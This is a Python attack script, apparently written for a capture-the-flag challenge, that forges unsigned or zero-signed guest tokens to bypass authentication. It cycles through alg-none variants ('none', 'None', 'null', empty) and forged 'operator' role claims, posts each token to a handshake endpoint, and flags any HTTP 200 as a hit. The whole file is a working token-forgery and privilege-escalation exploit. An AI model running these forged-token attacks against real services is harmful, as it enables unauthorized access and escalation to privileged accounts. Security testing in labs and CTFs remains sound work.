#!/usr/bin/env python3
"""Test payload-level alg/alg-none confusion in the 2-part guest token."""
import sys, json, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})

def main():
    now = int(time.time())
    base = {"typ": "guest", "sub": "guest-00000000", "iat": now}
    cases = []
    for algval in ["none", "None", "NONE", "null", "", "HS256", "none."]:
        c = dict(base); c["alg"] = algval
        cases.append(("guest_alg_" + algval, c))
    for algval in ["none", "None", "NONE", "HS256"]:
        c = {"alg": algval, "typ": "operator", "sub": "operator", "iat": now}
        cases.append(("op_alg_" + algval, c))
    c = {"alg": "none", "typ": "operator", "sub": "operator", "iat": now, "role": "operator"}
    cases.append(("op_alg_none_role", c))
    c = {"alg": "none"}
    cases.append(("only_alg_none", c))
    n = 0
    for tag, claims in cases:
        p = json.dumps(claims, separators=(",", ":")).encode()
        for sig in ["", b64u(b"\x00" * 32)]:
            tok = b64u(p) + "." + sig
            st, hd, b = hs(tok)
            n += 1
            print(tag, "siglen", len(sig), "=>", st, b[:80], flush=True)
            if st == 200:
                print("HIT!!!", tag, tok, flush=True)
            time.sleep(0.65)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
